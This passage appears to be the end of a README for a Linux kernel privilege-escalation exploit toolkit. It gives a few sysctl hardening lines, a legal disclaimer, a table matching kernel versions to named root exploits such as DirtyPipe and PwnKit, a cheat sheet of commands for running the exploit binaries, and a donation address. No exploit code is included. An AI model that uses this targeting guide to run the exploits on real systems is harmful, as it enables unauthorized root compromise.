sysctl -w kernel.dmesg_restrict=1
sysctl -w kernel.kptr_restrict=2
sysctl -w kernel.unprivileged_bpf_disabled=1
```

---

##  Legal Notice

For authorized penetration testing, bug bounty programs, and educational purposes only. Unauthorized access to computer systems is illegal under:
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act 1990 - UK
- EU Cybersecurity Act

This toolkit is provided for:
- **Authorized penetration testing**
- **Security research in controlled environments**
- **CVE verification and testing**
- **Educational purposes**

### Prohibited Use

**DO NOT use this toolkit for:**
- Unauthorized access to systems
- Malicious purposes
- Attacking systems without explicit permission
- Any illegal activities

### Disclaimer

**USE AT YOUR OWN RISK.** Author assumes NO LIABILITY for misuse.
By using this tool, you confirm you have explicit authorization to test target systems.

---

## Quick Reference

### Exploit Selection Guide

| Your Kernel | Recommended Exploits |
|-------------|---------------------|
| 2.6.x - 3.x | netfilter OOB, OverlayFS |
| 3.9 - 5.7 | **skb_shift**, **GRO Flag Loss** (13 years affected!) |
| 4.x | OverlayFS, PwnKit, Polkit D-Bus |
| 5.8 - 5.16 | **DirtyPipe** (highly reliable) |
| 5.18 - 7.0 | **Dirty Pedit** (< 1 sec!), PACKET_EDIT_MEME, CopyFail |
| 6.12.x | **IPv6 Frag Escape** (RHEL/CentOS 10) |
| 7.0 - 7.1-rc5 | **Dirty Pedit**, CopyFail, Fragnesia, skb_shift, GRO |

### Command Cheat Sheet

```bash
# Basic usage
./xpl2026                          # Interactive menu

# Auto-exploit
./xpl2026 << EOF
0
EOF

# Specific exploit
./xpl2026 << EOF
9
EOF

# View information
./xpl2026 << EOF
99
EOF

# Direct execution
./dirtypipe-static                 # Run exploit directly
```
---
**Buy me a Coffee:**
```
₿ BTC: 17sbbeTzDMP4aMELVbLW78Rcsj4CDRBiZh
```
© 2026 khadafigans
